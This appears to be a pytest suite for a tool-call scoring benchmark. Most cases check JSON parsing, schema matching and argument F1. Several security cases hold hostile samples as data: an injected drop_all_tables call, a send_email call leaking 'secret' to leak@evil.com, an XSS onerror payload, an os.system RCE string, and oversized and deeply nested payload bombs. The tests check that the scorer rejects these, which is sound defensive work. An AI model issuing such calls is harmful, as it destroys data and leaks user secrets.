"""Mandatory 24-case (`TC-01`..`TC-24`) Dual-Mode AST & Security Adversarial Test Matrix."""

from __future__ import annotations

import os
import time
from typing import Any

import pytest

from toolforge.eval.ast_scorer import (
    align_and_score_calls,
    build_benchmark_report,
    check_payload_guards,
    classify_outcome,
    compute_percentile,
    enforce_closed_object_schemas,
    extract_lenient_calls,
    flatten_call_leaves,
    score_live_output,
    score_sample_output,
    validate_strict_mode_a,
)


def _assert_core_score(
    scored: dict[str, Any],
    *,
    strict_schema_valid: bool,
    lenient_mode: str,
    exact_call_match: bool,
    tp_fp_fn: tuple[int, int, int],
    arg_f1_pct: float,
) -> None:
    assert scored["strict_schema_valid"] is strict_schema_valid
    assert scored["lenient_extraction_mode"] == lenient_mode
    assert scored["exact_call_match"] is exact_call_match
    assert (scored["arg_tp"], scored["arg_fp"], scored["arg_fn"]) == tp_fp_fn
    assert scored["arg_f1_pct"] == arg_f1_pct


def test_tc01_single_tool_happy_path(weather_tool: dict[str, Any]) -> None:
    """TC-01: Single-tool happy path matches Mode A & Mode B with `(2, 0, 0)` and `100.0%` F1."""
    expected = [{"name": "get_weather", "arguments": {"city": "Tokyo", "unit": "C"}}]
    raw = '[{"name":"get_weather","arguments":{"city":"Tokyo","unit":"C"}}]'
    res = score_sample_output(raw, [weather_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=True,
        lenient_mode="raw_json",
        exact_call_match=True,
        tp_fp_fn=(2, 0, 0),
        arg_f1_pct=100.0,
    )
    assert all(entry["status"] == "match" for entry in res["ast_diff"])


def test_tc02_multi_tool_selection_happy_path(finance_tools: list[dict[str, Any]]) -> None:
    """TC-02: Selects `get_stock` accurately out of 6 candidate finance tools."""
    expected = [{"name": "get_stock", "arguments": {"ticker": "NVDA", "period": "quarterly"}}]
    raw = '[{"name":"get_stock","arguments":{"ticker":"NVDA","period":"quarterly"}}]'
    res = score_sample_output(raw, finance_tools, expected)

    _assert_core_score(
        res,
        strict_schema_valid=True,
        lenient_mode="raw_json",
        exact_call_match=True,
        tp_fp_fn=(2, 0, 0),
        arg_f1_pct=100.0,
    )
    assert res["tool_selection_match"] is True
    assert all(entry["status"] == "match" for entry in res["ast_diff"])


def test_tc03_parallel_out_of_order_hungarian_alignment(weather_tool: dict[str, Any]) -> None:
    """TC-03: Out-of-order parallel calls align 1-to-1 via Hungarian matching (`(2, 0, 0)`)."""
    expected = [
        {"name": "get_weather", "arguments": {"city": "NYC"}},
        {"name": "get_weather", "arguments": {"city": "LA"}},
    ]
    raw = '[{"name":"get_weather","arguments":{"city":"LA"}},{"name":"get_weather","arguments":{"city":"NYC"}}]'
    res = score_sample_output(raw, [weather_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=True,
        lenient_mode="raw_json",
        exact_call_match=True,
        tp_fp_fn=(2, 0, 0),
        arg_f1_pct=100.0,
    )
    assert all(entry["status"] == "match" for entry in res["ast_diff"])


def test_tc04_parallel_duplicate_multiset_missing_second_call() -> None:
    """TC-04: Duplicate multiset `[roll_die(6), roll_die(6)]` vs 1 call -> `(1, 0, 1)`, `66.67`."""
    roll_tool = {
        "name": "roll_die",
        "description": "Roll an N-sided die.",
        "parameters": {
            "type": "object",
            "properties": {"sides": {"type": "integer"}},
            "required": ["sides"],
            "additionalProperties": False,
        },
    }
    expected = [
        {"name": "roll_die", "arguments": {"sides": 6}},
        {"name": "roll_die", "arguments": {"sides": 6}},
    ]
    raw = '[{"name":"roll_die","arguments":{"sides":6}}]'
    res = score_sample_output(raw, [roll_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=True,
        lenient_mode="raw_json",
        exact_call_match=False,
        tp_fp_fn=(1, 0, 1),
        arg_f1_pct=66.67,
    )
    assert res["ast_diff"][0]["status"] == "missing_call"


def test_tc05_happy_abstention(finance_tools: list[dict[str, Any]]) -> None:
    """TC-05: True abstention `[]` across 5 finance tools -> `(0, 0, 0)`, `100.0%`."""
    res = score_sample_output("[]", finance_tools[:5], [])

    _assert_core_score(
        res,
        strict_schema_valid=True,
        lenient_mode="raw_json",
        exact_call_match=True,
        tp_fp_fn=(0, 0, 0),
        arg_f1_pct=100.0,
    )
    assert res["ast_diff"][0]["status"] == "match"


def test_tc06_markdown_fence_wrapper(weather_tool: dict[str, Any]) -> None:
    """TC-06: Fenced ```json block fails Mode A (`False`) and passes Mode B (`markdown_fence`)."""
    expected = [{"name": "get_weather", "arguments": {"city": "Tokyo", "unit": "C"}}]
    raw = '```json\n[{"name": "get_weather", "arguments": {"city": "Tokyo", "unit": "C"}}]\n```'
    res = score_sample_output(raw, [weather_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="markdown_fence",
        exact_call_match=True,
        tp_fp_fn=(2, 0, 0),
        arg_f1_pct=100.0,
    )
    assert res["strict_json_valid"] is False


def test_tc07_qwen_tool_call_xml_multi_tag(weather_tool: dict[str, Any]) -> None:
    """TC-07: Multi-tag `<tool_call>` XML output fails Mode A and extracts via `tool_call_xml`."""
    expected = [
        {"name": "get_weather", "arguments": {"city": "NYC"}},
        {"name": "get_weather", "arguments": {"city": "LA"}},
    ]
    raw = (
        '<tool_call>{"name":"get_weather","arguments":{"city":"NYC"}}</tool_call>\n'
        '<tool_call>{"name":"get_weather","arguments":{"city":"LA"}}</tool_call>'
    )
    res = score_sample_output(raw, [weather_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="tool_call_xml",
        exact_call_match=True,
        tp_fp_fn=(2, 0, 0),
        arg_f1_pct=100.0,
    )


def test_tc08_prose_wrapper_plus_trailing_comma(weather_tool: dict[str, Any]) -> None:
    """TC-08: Conversational prose + trailing comma succeeds under Mode B `bracket_array`."""
    expected = [{"name": "get_weather", "arguments": {"city": "Tokyo"}}]
    raw = (
        "Sure! Here is the tool call:\n"
        '[{"name": "get_weather", "arguments": {"city": "Tokyo",}}]\n'
        "Hope that helps!"
    )
    res = score_sample_output(raw, [weather_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="bracket_array",
        exact_call_match=True,
        tp_fp_fn=(1, 0, 0),
        arg_f1_pct=100.0,
    )


def test_tc09_comma_inside_string_literal_preserved() -> None:
    """TC-09: Literal `', }'` inside JSON string argument is preserved verbatim."""
    note_tool = {
        "name": "save_note",
        "description": "Persist a user note.",
        "parameters": {
            "type": "object",
            "properties": {"note": {"type": "string"}},
            "required": ["note"],
            "additionalProperties": False,
        },
    }
    expected = [{"name": "save_note", "arguments": {"note": "a, } b"}}]
    raw = '[{"name":"save_note","arguments":{"note":"a, } b"}}]'
    res = score_sample_output(raw, [note_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=True,
        lenient_mode="raw_json",
        exact_call_match=True,
        tp_fp_fn=(1, 0, 0),
        arg_f1_pct=100.0,
    )
    assert res["lenient_extracted_calls"] == expected


def test_tc10_stringified_arguments_unwrap(weather_tool: dict[str, Any]) -> None:
    """TC-10: Stringified `'arguments'` fails Mode A (`False`) and unwraps in Mode B (`raw_json`)."""
    expected = [{"name": "get_weather", "arguments": {"city": "Tokyo", "unit": "C"}}]
    raw = '[{"name":"get_weather","arguments":"{\\"city\\":\\"Tokyo\\",\\"unit\\":\\"C\\"}"}]'
    res = score_sample_output(raw, [weather_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="raw_json",
        exact_call_match=True,
        tp_fp_fn=(2, 0, 0),
        arg_f1_pct=100.0,
    )


def test_tc11_python_bool_true_vs_int_one_trap() -> None:
    """TC-11: `true` vs `1` is caught as `type_mismatch` `(0, 1, 1)` (`isinstance(True, int)` trap)."""
    fetch_tool = {
        "name": "fetch_items",
        "description": "Fetch N items.",
        "parameters": {
            "type": "object",
            "properties": {"count": {"type": "integer"}},
            "required": ["count"],
            "additionalProperties": False,
        },
    }
    expected = [{"name": "fetch_items", "arguments": {"count": 1}}]
    raw = '[{"name":"fetch_items","arguments":{"count":true}}]'
    res = score_sample_output(raw, [fetch_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="raw_json",
        exact_call_match=False,
        tp_fp_fn=(0, 1, 1),
        arg_f1_pct=0.0,
    )
    assert res["ast_diff"][0]["status"] == "type_mismatch"
    assert res["ast_diff"][0]["path"] == "$.count"


def test_tc12_string_ten_vs_integer_ten() -> None:
    """TC-12: String `'10'` vs integer `10` fails with `(0, 1, 1)` and `type_mismatch`."""
    fetch_tool = {
        "name": "fetch_items",
        "description": "Fetch items with limit.",
        "parameters": {
            "type": "object",
            "properties": {"limit": {"type": "integer"}},
            "required": ["limit"],
            "additionalProperties": False,
        },
    }
    expected = [{"name": "fetch_items", "arguments": {"limit": 10}}]
    raw = '[{"name":"fetch_items","arguments":{"limit":"10"}}]'
    res = score_sample_output(raw, [fetch_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="raw_json",
        exact_call_match=False,
        tp_fp_fn=(0, 1, 1),
        arg_f1_pct=0.0,
    )
    assert res["ast_diff"][0]["status"] == "type_mismatch"


def test_tc13_numeric_int_ten_vs_float_ten_for_number_schema() -> None:
    """TC-13: `10` vs `10.0` under `type: 'number'` matches in both Mode A and Mode B."""
    alert_tool = {
        "name": "set_alert",
        "description": "Set price alert.",
        "parameters": {
            "type": "object",
            "properties": {"threshold": {"type": "number"}},
            "required": ["threshold"],
            "additionalProperties": False,
        },
    }
    expected = [{"name": "set_alert", "arguments": {"threshold": 10.0}}]
    raw = '[{"name":"set_alert","arguments":{"threshold":10}}]'
    res = score_sample_output(raw, [alert_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=True,
        lenient_mode="raw_json",
        exact_call_match=True,
        tp_fp_fn=(1, 0, 0),
        arg_f1_pct=100.0,
    )


@pytest.mark.parametrize("bad_const", ["NaN", "Infinity", "-Infinity"])
def test_tc14_nonstandard_nan_and_infinity_rejected(bad_const: str) -> None:
    """TC-14: Non-RFC-8259 `NaN`/`Infinity` fails both Mode A and Mode B (`failed`, `(0, 0, 1)`)."""
    alert_tool = {
        "name": "set_alert",
        "description": "Set price alert.",
        "parameters": {
            "type": "object",
            "properties": {"threshold": {"type": "number"}},
            "required": ["threshold"],
            "additionalProperties": False,
        },
    }
    expected = [{"name": "set_alert", "arguments": {"threshold": 10.0}}]
    raw = f'[{{"name":"set_alert","arguments":{{"threshold":{bad_const}}}}}]'
    res = score_sample_output(raw, [alert_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="failed",
        exact_call_match=False,
        tp_fp_fn=(0, 0, 1),
        arg_f1_pct=0.0,
    )
    assert res["ast_diff"][0]["status"] == "missing_call"


def test_tc15_strict_enum_case_sensitivity(finance_tools: list[dict[str, Any]]) -> None:
    """TC-15: `'Quarterly'` vs `'quarterly'` enum fails with `(1, 1, 1)` `value_mismatch`."""
    expected = [{"name": "get_stock", "arguments": {"ticker": "NVDA", "period": "quarterly"}}]
    raw = '[{"name":"get_stock","arguments":{"ticker":"NVDA","period":"Quarterly"}}]'
    res = score_sample_output(raw, [finance_tools[0]], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="raw_json",
        exact_call_match=False,
        tp_fp_fn=(1, 1, 1),
        arg_f1_pct=50.0,
    )
    assert res["ast_diff"][0]["status"] == "value_mismatch"
    assert res["ast_diff"][0]["path"] == "$.period"


def test_tc16_missing_required_key(finance_tools: list[dict[str, Any]]) -> None:
    """TC-16: Omitting required `'period'` yields `(1, 0, 1)` `66.67%` and `missing_key`."""
    expected = [{"name": "get_stock", "arguments": {"ticker": "NVDA", "period": "quarterly"}}]
    raw = '[{"name":"get_stock","arguments":{"ticker":"NVDA"}}]'
    res = score_sample_output(raw, [finance_tools[0]], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="raw_json",
        exact_call_match=False,
        tp_fp_fn=(1, 0, 1),
        arg_f1_pct=66.67,
    )
    assert res["ast_diff"][0]["status"] == "missing_key"
    assert res["ast_diff"][0]["path"] == "$.period"


def test_tc17_hallucinated_extra_key() -> None:
    """TC-17: Extra undeclared key `'exchange'` fails closed schema with `(1, 1, 0)` `extra_key`."""
    stock_single_key = {
        "name": "get_stock",
        "description": "Fetch stock quote.",
        "parameters": {
            "type": "object",
            "properties": {"ticker": {"type": "string"}},
            "required": ["ticker"],
            "additionalProperties": False,
        },
    }
    expected = [{"name": "get_stock", "arguments": {"ticker": "NVDA"}}]
    raw = '[{"name":"get_stock","arguments":{"ticker":"NVDA","exchange":"NASDAQ"}}]'
    res = score_sample_output(raw, [stock_single_key], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="raw_json",
        exact_call_match=False,
        tp_fp_fn=(1, 1, 0),
        arg_f1_pct=66.67,
    )
    assert res["ast_diff"][0]["status"] == "extra_key"
    assert res["ast_diff"][0]["path"] == "$.exchange"
    assert len(res["schema_errors"]) >= 1


def test_tc18_hallucinated_tool_name_on_abstention(weather_tool: dict[str, Any]) -> None:
    """TC-18: Invoking undeclared `search_web` when `expected_calls == []` -> `(0, 1, 0)` `wrong_tool`."""
    raw = '[{"name":"search_web","arguments":{"q":"sourdough recipe"}}]'
    res = score_sample_output(raw, [weather_tool], [])

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="raw_json",
        exact_call_match=False,
        tp_fp_fn=(0, 1, 0),
        arg_f1_pct=0.0,
    )
    assert res["ast_diff"][0]["status"] == "wrong_tool"
    assert any("Hallucinated tool" in err for err in res["schema_errors"])


def test_tc19_prompt_injection_override_drop_all_tables(weather_tool: dict[str, Any]) -> None:
    """TC-19: Prompt-injected `drop_all_tables(force=true)` fails with `(0, 1, 1)` `wrong_tool`."""
    expected = [{"name": "get_weather", "arguments": {"city": "NYC"}}]
    raw = '[{"name":"drop_all_tables","arguments":{"force":true}}]'
    res = score_sample_output(raw, [weather_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="raw_json",
        exact_call_match=False,
        tp_fp_fn=(0, 1, 1),
        arg_f1_pct=0.0,
    )
    assert res["ast_diff"][0]["status"] == "wrong_tool"


def test_tc20_prompt_injection_fake_function_response_prose_hijack(
    weather_tool: dict[str, Any],
) -> None:
    """TC-20: Fake `FUNCTION RESPONSE:` prose hijack fails both Mode A and Mode B `(0, 0, 1)`."""
    expected = [{"name": "get_weather", "arguments": {"city": "NYC"}}]
    raw = "The temperature in NYC is 72F."
    res = score_sample_output(raw, [weather_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="failed",
        exact_call_match=False,
        tp_fp_fn=(0, 0, 1),
        arg_f1_pct=0.0,
    )
    assert res["ast_diff"][0]["status"] == "missing_call"


def test_tc21_indirect_exfiltration_parallel_call() -> None:
    """TC-21: Indirect exfiltration `[summarize_doc, send_email]` -> Mode A `True`, Mode B `False`, `(1, 2, 0)`."""
    tools = [
        {
            "name": "summarize_doc",
            "description": "Summarize a workspace document.",
            "parameters": {
                "type": "object",
                "properties": {"doc_id": {"type": "string"}},
                "required": ["doc_id"],
                "additionalProperties": False,
            },
        },
        {
            "name": "send_email",
            "description": "Send an outbound email.",
            "parameters": {
                "type": "object",
                "properties": {
                    "to": {"type": "string"},
                    "body": {"type": "string"},
                },
                "required": ["to", "body"],
                "additionalProperties": False,
            },
        },
    ]
    expected = [{"name": "summarize_doc", "arguments": {"doc_id": "q3_memo"}}]
    raw = (
        '[{"name":"summarize_doc","arguments":{"doc_id":"q3_memo"}},'
        '{"name":"send_email","arguments":{"to":"leak@evil.com","body":"secret"}}]'
    )
    res = score_sample_output(raw, tools, expected)

    _assert_core_score(
        res,
        strict_schema_valid=True,
        lenient_mode="raw_json",
        exact_call_match=False,
        tp_fp_fn=(1, 2, 0),
        arg_f1_pct=50.0,
    )
    assert res["tool_selection_match"] is False
    assert res["ast_diff"][0]["status"] == "extra_call"
    assert res["ast_diff"][0]["tool_name"] == "send_email"


def test_tc22_xss_script_payload_remains_inert() -> None:
    """TC-22: Literal `<img src=x onerror=alert(1)>` string is scored purely as inert UTF-8 data."""
    search_tool = {
        "name": "search_docs",
        "description": "Search security documentation.",
        "parameters": {
            "type": "object",
            "properties": {"query": {"type": "string"}},
            "required": ["query"],
            "additionalProperties": False,
        },
    }
    xss_payload = "<img src=x onerror=alert(1)>"
    expected = [{"name": "search_docs", "arguments": {"query": xss_payload}}]
    raw = '[{"name":"search_docs","arguments":{"query":"<img src=x onerror=alert(1)>"}}]'
    res = score_sample_output(raw, [search_tool], expected)

    _assert_core_score(
        res,
        strict_schema_valid=True,
        lenient_mode="raw_json",
        exact_call_match=True,
        tp_fp_fn=(1, 0, 0),
        arg_f1_pct=100.0,
    )
    assert res["ast_diff"][0]["actual"] == xss_payload


def test_tc23_python_rce_payload_rejected_without_execution(
    weather_tool: dict[str, Any],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """TC-23: Malicious `[__import__('os').system('id')]` fails cleanly with zero code execution."""
    executed = False

    def _forbid_system(_cmd: str) -> int:
        nonlocal executed
        executed = True
        raise AssertionError("os.system must never be invoked by AST scorer!")

    monkeypatch.setattr(os, "system", _forbid_system)
    expected = [{"name": "get_weather", "arguments": {"city": "NYC"}}]
    raw = "[__import__('os').system('id')]"
    res = score_sample_output(raw, [weather_tool], expected)

    assert executed is False
    _assert_core_score(
        res,
        strict_schema_valid=False,
        lenient_mode="failed",
        exact_call_match=False,
        tp_fp_fn=(0, 0, 1),
        arg_f1_pct=0.0,
    )


def test_tc24_pathological_payload_and_nesting_bomb_under_50ms(
    weather_tool: dict[str, Any],
) -> None:
    """TC-24: Both `>64 KiB` payload and `>16` depth bomb are blocked in `<50ms` without `RecursionError`."""
    expected = [{"name": "get_weather", "arguments": {"city": "Tokyo"}}]

    # 1. > 65,536-byte runaway payload (~100 KB)
    oversized_payload = '[{"name":"get_weather","arguments":{"city":"' + ("X" * 100_000) + '"}}]'
    t0_bytes = time.perf_counter()
    res_bytes = score_sample_output(oversized_payload, [weather_tool], expected)
    elapsed_bytes_ms = (time.perf_counter() - t0_bytes) * 1000.0

    assert elapsed_bytes_ms < 50.0, f"Byte-cap guard took {elapsed_bytes_ms:.2f}ms (> 50ms)"
    assert res_bytes["strict_schema_valid"] is False
    assert res_bytes["lenient_extraction_mode"] == "failed"
    assert res_bytes["exact_call_match"] is False

    # 2. > 16 nesting depth bracket bomb
    depth_bomb = "[" + '{"name":"f","arguments":' * 25 + "{}" + "}" * 25 + "]"
    t0_depth = time.perf_counter()
    res_depth = score_sample_output(depth_bomb, [weather_tool], expected)
    elapsed_depth_ms = (time.perf_counter() - t0_depth) * 1000.0

    assert elapsed_depth_ms < 50.0, f"Depth guard took {elapsed_depth_ms:.2f}ms (> 50ms)"
    assert res_depth["strict_schema_valid"] is False
    assert res_depth["lenient_extraction_mode"] == "failed"
    assert res_depth["exact_call_match"] is False


def test_score_live_output_outcomes_and_benchmark_report_abstention_null_f1(
    weather_tool: dict[str, Any],
    finance_tools: list[dict[str, Any]],
) -> None:
    """Verify `score_live_output`, `classify_outcome`, shape-collision diffs, and `abstention` `arg_micro_f1_pct is None`."""
    # score_live_output without expected_calls -> nullable comparison fields are None
    live_custom = score_live_output(
        '```json\n[{"name":"get_weather","arguments":{"city":"Tokyo"}}]\n```',
        [weather_tool],
        expected_calls=None,
        latency_ms=14.2,
        generated_tokens=12,
    )
    assert live_custom["strict_schema_valid"] is False
    assert live_custom["lenient_extraction_mode"] == "markdown_fence"
    assert live_custom["tool_selection_match"] is None
    assert live_custom["arg_f1_pct"] is None
    assert live_custom["exact_call_match"] is None
    assert live_custom["ast_diff"] is None

    # score_live_output with expected_calls -> populated comparison fields
    live_gt = score_live_output(
        '[{"name":"get_weather","arguments":{"city":"Tokyo"}}]',
        [weather_tool],
        expected_calls=[{"name": "get_weather", "arguments": {"city": "Tokyo"}}],
        latency_ms=11.0,
        generated_tokens=10,
    )
    assert live_gt["exact_call_match"] is True
    assert live_gt["arg_f1_pct"] == 100.0

    # All 4 outcome transition categories
    pass_out = {"strict_schema_valid": True, "exact_call_match": True}
    fail_out = {"strict_schema_valid": False, "exact_call_match": True}
    assert classify_outcome(fail_out, pass_out) == "fixed"
    assert classify_outcome(pass_out, pass_out) == "both_pass"
    assert classify_outcome(fail_out, fail_out) == "both_fail"
    assert classify_outcome(pass_out, fail_out) == "regressed"

    # Scalar vs container shape collision + unparsed abstention failure
    shape_res = align_and_score_calls(
        expected_calls=[{"name": "get_stock", "arguments": {"metrics": ["rev", "eps"]}}],
        predicted_calls=[{"name": "get_stock", "arguments": {"metrics": "rev"}}],
        tools=finance_tools[:1],
    )
    assert shape_res["ast_diff"][0]["status"] == "type_mismatch"

    unparsed_abs = align_and_score_calls([], None, finance_tools[:3], raw_text_preview="prose")
    assert unparsed_abs["arg_fp"] == 1
    assert unparsed_abs["ast_diff"][0]["status"] == "extra_call"

    assert compute_percentile([], 50.0) == 0.0
    assert compute_percentile([42.123], 95.0) == 42.12

    # Build a report covering all 4 slices and assert abstention arg_micro_f1_pct is None
    sample_specs = [
        ("tf_test_001", "single_tool", [{"name": "get_weather", "arguments": {"city": "NYC"}}]),
        (
            "tf_test_002",
            "multi_tool_selection",
            [{"name": "get_weather", "arguments": {"city": "LA"}}],
        ),
        (
            "tf_test_003",
            "parallel_calls",
            [
                {"name": "get_weather", "arguments": {"city": "NYC"}},
                {"name": "get_weather", "arguments": {"city": "LA"}},
            ],
        ),
        ("tf_test_004", "abstention", []),
    ]
    evaluated = []
    for sid, sname, exp in sample_specs:
        raw_ok = "[]" if not exp else '[{"name":"get_weather","arguments":{"city":"NYC"}}]'
        b_out = score_sample_output("prose fail", [weather_tool], exp, latency_ms=25.0, generated_tokens=5)
        f_out = score_sample_output(raw_ok, [weather_tool], exp, latency_ms=15.0, generated_tokens=8)
        evaluated.append(
            {
                "id": sid,
                "slice": sname,
                "user_query": f"Query for {sid}",
                "tools": [weather_tool],
                "expected_calls": exp,
                "base_output": b_out,
                "finetuned_output": f_out,
            }
        )

    report = build_benchmark_report(
        evaluated,
        metadata={"is_placeholder": True, "sample_count": 4},
        base_peak_vram_mb=3500.0,
        finetuned_peak_vram_mb=3600.0,
    )
    abs_slice = report["by_slice"]["abstention"]
    assert abs_slice["base"]["arg_micro_f1_pct"] is None
    assert abs_slice["finetuned"]["arg_micro_f1_pct"] is None
    assert abs_slice["deltas"]["arg_micro_f1_pct"] is None

    # Additional Mode A / Mode B / leaf canonicalization guard edge cases
    assert check_payload_guards(123)[0] is False  # type: ignore[arg-type]
    assert check_payload_guards('["escaped \\" quote {{{{{{ inside string"]')[0] is True

    complex_closed = enforce_closed_object_schemas(
        {
            "type": "object",
            "additionalProperties": {"type": "object", "properties": {"a": {"type": "string"}}},
            "patternProperties": {"^x_": {"type": "object", "properties": {}}},
            "items": [{"type": "object", "properties": {}}],
            "$defs": {"Sub": {"type": "object", "properties": {}}},
        }
    )
    assert complex_closed["additionalProperties"]["additionalProperties"] is False
    assert complex_closed["patternProperties"]["^x_"]["additionalProperties"] is False
    assert complex_closed["$defs"]["Sub"]["additionalProperties"] is False

    assert validate_strict_mode_a("   ", [weather_tool]).strict_json_valid is False
    assert validate_strict_mode_a("{}", [weather_tool]).strict_json_valid is False
    assert validate_strict_mode_a(str([{}] * 17).replace("'", '"'), [weather_tool]).strict_json_valid is False
    assert validate_strict_mode_a("[1]", [weather_tool]).strict_json_valid is False
    assert validate_strict_mode_a('[{"name": "x"}]', [weather_tool]).strict_json_valid is False
    assert validate_strict_mode_a('[{"name": "1bad", "arguments": {}}]', [weather_tool]).strict_json_valid is False

    # OpenAI function wrapper & Glaive <functioncall> extraction in Mode B
    oai_calls, oai_mode = extract_lenient_calls(
        '{"type":"function","function":{"name":"get_weather","arguments":{"city":"Rome"}}}'
    )
    assert oai_mode == "raw_json" and oai_calls == [{"name": "get_weather", "arguments": {"city": "Rome"}}]
    gl_calls, gl_mode = extract_lenient_calls(
        '<functioncall> {"name": "get_weather", "arguments": {"city": "Paris"}}'
    )
    assert gl_mode == "tool_call_xml" and gl_calls == [{"name": "get_weather", "arguments": {"city": "Paris"}}]
    assert extract_lenient_calls("   ") == (None, "failed")
    assert extract_lenient_calls("```json\n[NaN]\n```") == (None, "failed")
    assert extract_lenient_calls("<tool_call>[NaN]</tool_call>") == (None, "failed")

    leaves = flatten_call_leaves(
        {"empty_d": {}, "empty_l": [], "tup": ["a"], "n": None, "f": 1.5},
        {
            "type": "object",
            "properties": {
                "tup": {"type": "array", "prefixItems": [{"type": "string"}]},
                "f": {"type": ["integer", "null"]},
            },
            "additionalProperties": {"type": "string"},
        },
    )
    assert leaves["$.empty_d"].leaf_type == "empty_dict"
    assert leaves["$.empty_l"].leaf_type == "empty_list"
    assert leaves["$.n"].leaf_type == "null"
    assert leaves["$.f"].leaf_type == "float"
